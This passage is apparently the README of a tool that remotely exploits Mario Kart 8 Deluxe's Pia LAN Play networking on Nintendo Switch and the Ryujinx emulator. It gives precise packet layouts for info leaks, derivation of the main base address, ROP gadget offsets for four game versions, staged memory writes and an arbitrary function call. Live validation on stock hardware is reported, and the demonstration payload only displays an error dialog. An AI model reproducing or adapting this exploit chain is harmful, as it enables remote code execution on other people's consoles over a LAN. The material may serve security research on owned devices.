2. **W leak:** plaintext Pia type-1 `0x4c` packet with flags `0x01` (bit2
   clear preserves the UDP source StationAddress for the reply), protocol
   `0x4400`, body length `0x10`, `body[0]=3`, and
   `body[0xc..0xf]=BE32((low16(victimIPv4)<<16)|port)` for
   `0xc000..0xc003`. Reply is unwrapped as type-1 plaintext (`payload =
   packet[0x24..]`) or type-2 AES-GCM using `K_pia` with candidate IV IPs
   `[victimLanIp, sourceIp, "127.0.0.1"]`; require `proto=0x4400`,
   `body.length>=0x26`, `body[0]==4`; read `W20/W28/W2c` at body offsets
   `0x16/0x1e/0x22`.
3. **L-5 direct-echo main-base leak:** 13 plaintext Pia type-1 StationProtocol
   `0x1400` fake creations (raw `0x93`, flags `0x01`, `L=0x57`, `body[2]=8`,
   `body[3]=0`, UID `W20` at `body[4..0xb]`, two `0x23`-byte descriptor
   subrecords with unique `+0x12` fields `0x1000+i`/`0x2000+i`) from fresh
   source ports to fill station count from 1 to `N=14`. Each creation waits
   up to the 500 ms ACK timeout for a type-5 ACK (`proto=0x1400`, body 8 bytes,
   `body[0]=5`), retries with a fresh port/index on failure, and treats a
   count-full echo reply as "count already full". Then a fresh source port
   (first attempt source A port `45123`) sends the `0x5c0` direct echo:
   sub-message #1 `o=0, flags=0x01, L1=0x560, body[0]=3`; sub-message #2
   `o=0x578, flags=0x01, L=0xc, body={1,0,8,0,BE64(W20)}`. Echo reply
   unwrapped and parsed: require `proto=0x1400`, body `>=0x11`,
   `body[0]=2, body[1]=1, body[2]=8`; `vptr = LE64(body[10..16] || 0x00)`
   (7-byte fragment), validate `vptr & 0xfff == 0x560`,
   `main_base = vptr - 0x12d3560`, `main_base & 0xfff == 0`. If the echo was
   treated as a creation (type-5 ACK), a new fresh source port is used and the
   echo retried up to the internal echo-attempt limit, with a follow-up fill and
   up to the internal fill-cycle limit.
4. **Default clean-return display payloads:** staged V3-A clean-write B-1
   packets (one `ApplicationErrorArg` qword each; 8 for default `Mario Kristmas!`)
   followed by one V3-B clean-call packet invoking `ShowApplicationError(S)`;
   both use the dead-local `U` frame + `popG2` continuation described below.
   All packets are plaintext Pia type-1 LAN type-6 packets (proto `0x4400`,
   flags `0x05`, inner payload at body `+0x18`) from fresh source B port `45124`.
5. The Error applet blocks while open; after dismissal execution returns
   cleanly to normal update (UI responsive). A legacy blocking B-1 ROP
   builder remains internally only for historical unit vectors and is not used
   by the CLI.

### V3-A/V3-B clean-return display payloads (default)

Agent312 §2.3/§2.4 dead-local `U=B+0x368` continuation (keeps genuine update
saved registers at `U+0x30..0x58` untouched; `inner_len=0x390`, body `0x3a8`,
raw `0x3e4`; `payload[0x320..0x323]=0`; `U+0x00..0x17=0`,
`U+0x18=popG2 main+0x10cc`, `U+0x20..=0`):

- **V3-A clean qword write (staging primitive):** saved
  `B+0x348` x20=value, `B+0x350` x19=absolute target, `B+0x360` x30=storeX20
  (`main+0x73c40`). Epilogue -> storeX20 writes `[x19]=x20` -> loads
  `x30=popG2` at `SP=U+0x20` -> popG2 restores update registers/SP=C and
  returns to normal update (`main+0x96bc5c` v3.0.4 / `0x96bc74` v3.0.5).
  Both v3.0.4/v3.0.5 share gadgets; payload byte-identical.
- **V3-B clean one-arg call (final packet):** saved
  `B+0x348` x20=function, `B+0x350` x19=x0, `B+0x360` x30=SDK call gadget
  (`sdk+0x39a068` = `main+0x1de3068`), same `popG2` continuation. Used for
  `ShowApplicationError(S)` after staging `ApplicationErrorArg` at scratch
  `S=main+0x129b000` via 8 V3-A packets for default `Mario Kristmas!` (offsets
  `0x000/0x008/0x010/0x018/0x020/0x810/0x818/0x820`, 100 ms gaps); the applet blocks this
  thread in JoinLibraryApplet while open and resumes normal update after
  dismissal. Max text 36 ASCII bytes.

## Offline self-tests

`npm test` runs `node --test tests/core/*.test.ts tests/versions/*/*.test.ts` with no network and no Ryujinx
requirement. It verifies:

- AES-128-ECB FIPS-197 vector.
- AES-128-GCM NIST SP 800-38D test case 2, tag/ciphertext tamper rejection,
  and Pia type-2 IV construction/round-trip (including victim LAN IV fallback).
- HMAC-SHA256 and `K_pia` derivation against the §24.1 vector.
- Type-0 `0x369` query geometry and browse-tail `0x4f7..0x517` extraction.
- Type-3 request field (`192.168.1.108:0xc000 -> 0x016cc000`) and reply parse.
- Chain A prefill/creation/type7/Mesh geometry, SendJoinResponse vptr leak.
- Historical legacy N-1/K-1/L-3 ROP builder vectors retained for internal
  regression tests only (not used by the default flow).
- V3-A/V3-B clean-return display payloads: exact `0x390` inner / `0x3a8` body
  / `0x3e4` raw layout, saved regs, `popG2` continuation, V3-A staging/V3-B
  call vectors, and v3.0.5 byte-identity with v3.0.4.
- Auto probe: reply classifier (type 1/2, magic, `>=0x24`), 0x4c packet vector
  identical to `buildV304Type3Packet`, mocked-socket attempt/retry/noise/close
  state machine, ephemeral port avoiding the fixed source ports.
- Auto fingerprint selectors: `selectAutoProfileByVptr` accepts `0x560`
  (unified `V305_PROFILE`), `0x580` (`V400_PROFILE`), `0x620` (`V401_PROFILE`)
  and rejects unknown/misaligned/non-positive vptrs; `selectV4ProfileByVptr`
  still rejects `0x560` on the v4-only path.
- Auto CLI/preflight (36-byte clean-display text budget, removed payload/
  diagnostic/timing/override flags rejected as unknown) and
  mocked-stage orchestrator ordering: `K_pia` + `piaTickMs` -> encrypted
  type-2 W leak -> post-W probe -> leak/Chain A -> selection -> default
  clean-return display. Tests cover silent probe + Chain A `0x560` selecting
  v3 (8 V3-A staging packets + 1 V3-B ShowApplicationError call for default
  `Mario Kristmas!`, no N-1/K-1/L-3), v4 `0x580`/`0x620` selecting their
  profiles and running V4 clean-display rounds (N-1+L-3 per round, K-1 once;
  W3+F2 for default `Mario Kristmas!`, explicit W3+F1 `Hello World!` vector),
  and unknown/misaligned leaks aborting before every payload
  packet. Removed payload-mode flags are rejected as unknown options.
- v4.0.0 profile offsets/leak/low12 (`0x580`), Chain A/K-1 byte-identity with
  v4.0.1, N-1 diff confinement to V/pivot grid words, L-3 shifted gadget and
  scratch addresses, and CLI aliases/options.
- v3.0.5 profile metadata and factual shifted offsets (+`0x18` vs v3.0.4 at
  `callG3`/`parkRet`/`parkLoop`/etc.), byte-identical wire builders and
  byte-identical V3-A/V3-B payloads to v3.0.4, and CLI aliases/options.
- v4 clean-display payloads: 12-byte chunking/round planning (explicit
  `Hello World!` 4 chunks W3+F1, default `Mario Kristmas!` 5 chunks W3+F2,
  36-byte W3+W3+F2, 1-char W3+F0, empty F2; also `error_arg`
  chunk/round tests), exact N-1 W3/F0/F1/F2 wire bodies and L-3 display
  bodies/golden vectors for v4.0.1 and v4.0.0 offsets, profile gadget offsets,
  custom-seq `sendL3`, and mocked auto v4 multi-round orchestration (N-1+L-3
  per round, K-1 once, increasing versions/seqs, no legacy pivot/ROP).
  `tests/versions/v400/display.test.ts` covers the v4 display vectors.
- Version profiles (v3.0.4/v4.0.1 offsets, SDK arithmetic, leak low-12
  fingerprints, B-1/L-5 invariant geometry), `auto` selector/list output, and
  profile override cloning.
- v3.0.4 plaintext type-3 request (`0x4c`, flags `0x01`), reply unwrapping
  (type-1/type-2), W parser, creation packet (`0x93`), echo packet (`0x5c0`),
  echo reply vptr/main-base parse (dynamic example `0x097d7560 -> 0x08504000`),
  type-5 ACK parser.
- v3.0.4 unified B-1 `Hello World!` payload layout/addresses (`inner_len=0x478`,
  raw `0x4cc`, six exact stores at `S+0x000..0x818`, post-last frame at `0x408`,
  SDK call gadget `0x420`, final frame `Q=0x428` `park` at `Q+0x18`), B-1
  packet framing, text/store bounds (`36` max ASCII bytes, 37 rejected),
  and store-frame arithmetic for N=1..13 with N=14 rejected.
- CLI option parsing/validation (`--version` aliases/default/`auto`, target/text/
  verbose, invalid errors, and removed diagnostic/timing/override/payload flags
  rejected as unknown) and IPv4/broadcast helpers.

## Payload text limits (important)

`ApplicationErrorArg` has `0x800`-byte `dialogMessage` (`+0x14`) and
`fullScreenMessage` (`+0x814`) fields (safety max validated `0x7f0`), and
`--text` validates ASCII/NUL handling up to that limit. The default
clean-return display stages the argument in chunks/qwords, so the text budget
is limited:

- **Default clean-return display (all profiles + auto):** **36 ASCII bytes**
  maximum with both dialog and full-screen fields populated. v3 stages 8
  qwords for the default `Mario Kristmas!`/15 bytes and needs 12 stores at 36
  bytes; v4 chunks 12 bytes at a time (5 chunks for `Mario Kristmas!`, 8 chunks /
  W3+W3+F2 at 36 bytes). Text longer than 36 bytes fails CLI preflight before
  any network I/O.
- `--version auto` uses the same 36-byte budget; removed payload-mode flags
  are rejected as unknown options.

Longer text would require a bulk-copy/memcpy gadget or a different staging
leak, neither of which is implemented.

## Caveats / remaining unvalidated items

- The no-GDB v3.0.4 chain **has been live-validated on Ryujinx 1.4.0 fw
  23.5.0** (2026-12-23): type-0/K_pia, plaintext type-3 reply decoding,
  13-fill to count-full, direct-echo wire format/main-base leak, and
  `ShowApplicationError` from the B-1 worker thread all succeeded (Error
  applet created). Fill creations did not ACK in the live run; count-full was
  reached via the creation echo reply.
- **v3.0.5 is live-validated on Ryujinx (2026-12-23)** with the older shifted
  main-gadget chain: `exefs_305` differs from v3.0.4 only by two inserted
  game-code blocks shifting post-0x3b9ec4 addresses by +0x18; Pia/LAN code and
  wire geometry are byte-identical modulo that shift. The run leaked
  `vptr=0x97d7560` / `main_base=0x8504000`, sent B-1 with
  `call3=0x8bd7750`, `park=0x8e2abbc`, and Ryujinx logged
  `NowVersion: "3.0.5"`, `ServiceAm .ctor: Applet 'Error' created`. The
  unified SDK-gadget B-1 payload (same for 3.0.4/3.0.5) was then live-validated
  via default `auto` on both 3.0.5 and 3.0.4.
- **`auto` live Ryujinx matrix (all four succeeded):** v4.0.1 (Chain A low12
  `0x620`), v4.0.0 (`0x580`), v3.0.5 (initial probe silent; post-`K_pia` flow
  uses universal encrypted W + Chain A raw leak returning `vptr=0x97d7560`
  low12 `0x560` → unified SDK-gadget B-1, no N-1/K-1/L-3), and v3.0.4 (`0x560`
  → unified B-1). All four created the Error applet `Hello World!`; Ryujinx
  logs `NowVersion` + `ServiceAm .ctor: Applet 'Error' created`.
- **Default clean-return display live validation status:** live-validated on
  Ryujinx 1.4.0 for v4.0.1, v4.0.0 and v3.0.5 (2026-12-24) and on stock
  Switch 1 hardware for MK8DX v3.0.5 (2026-12-24): the `Hello World!` Error
  applet appears, blocks while open, and after dismissal the player-selection
  UI resumes and accepts input. v3.0.4 clean-return display is still
  offline/static-tested only; Switch 2 and other firmware versions remain
  unvalidated. Residual H/P details for v4 clean-display: repeated plaintext
  N-1 staging after K-1/clean L-3 return, helper zero status dwords at
  `job+0xdb4..0xdbc`, increasing version/seq acceptance, heap alignment, and
  applet text rendering.
- Removed experimental/diagnostic payload flags now fail as unknown options.
  Legacy blocking ROP builders remain internally only for historical unit
  vectors and are not reachable from the CLI.
- `auto` is guaranteed only for the four known image fingerprints
  (`0x560` v3.0.4/v3.0.5, `0x580` 4.0.0, `0x620` 4.0.1); a future build
  sharing a low12 fingerprint cannot be detected over the network, so explicit
  profiles remain for verified other images.
- Scratch `main+0x129b000` was written and consumed by the ROP live on
  Ryujinx and stock Switch 1/Switch 2 hardware (`ApplicationErrorArg` displayed
  successfully).
- The type-3 W leak is **host-only** (`isHost=1`, `manager+0xb4=1`). The
  client-victim W20 port brute-force fallback from 304A §4.4 is **not
  implemented**; this flow targets a LAN Play host room.
- Type-3 request flags must keep bit2 clear (`0x01`); `0x05` was tested live
  and suppressed the reply. B-1 still uses LAN type-6 flags `0x05`.
- B-1 is sent to UDP `:40000` (the port used dynamically in §17.5/§19); the
  `0xc000..0xc003` listeners are not targeted.
- Only v3.0.4, v3.0.5, v4.0.0 and v4.0.1 profiles (plus `auto` selection
  among their fingerprints) exist. Other versions (v3.0.0–3.0.3, Switch 2
  Edition, base v1.0.0) are not offset-compatible without their extracted
  `main` NSO and a new profile.
- v4.0.0 and v3.0.5 have been live-validated on Ryujinx (Error applet
  created); stock-hardware validation on Switch 1/Switch 2 (module spacing,
  PAC/BTI, scratch liveness, applet launch, clean-return V3-A/V3-B/V4
  clean-display behavior) remains pending.

## Stock hardware notes

For a non-loopback target simply use `--target <console LAN IPv4>`; the tool
auto-detects the source/victim LAN IPv4 and subnet broadcast.

- Validated on stock Switch 1 (v3.0.5 and fw 23.6.0 + v4.0.1) and stock
  Switch 2 fw 23.5.0 (Switch 1 MK8DX v3.0.5 BC). Switch 2 BC inserts compat
  modules between `main` and `sdk`, shifting `sdk_base` to `main_base + 0xf3e0000`
  for v3 (native `0x1a49000` + `0xd997000`); auto-detected from `main_base`.
  Switch 2 v4.0.x is intentionally untested (offline fw 23.5.0, single copy).
- Only test on your own hardware after explicit approval; do not run against
  Nintendo online services.
- **Fully close and relaunch MK8DX** when resetting a LAN Play host room
  (HOME → X → Close); merely leaving/re-entering the room can leave stale Pia
  transport sockets (`hostConnectionId` port increments `0xc001`, `0xc002`).
  Disconnect any VPN or enable local-LAN split-tunnel bypass during tests, as
  VPN clients can disrupt local UDP routing/firewalling even when `en0` is
  auto-detected.
- LDN/local-wireless testing requires an approved experiment plan; this
  program targets the LAN Play UDP path.
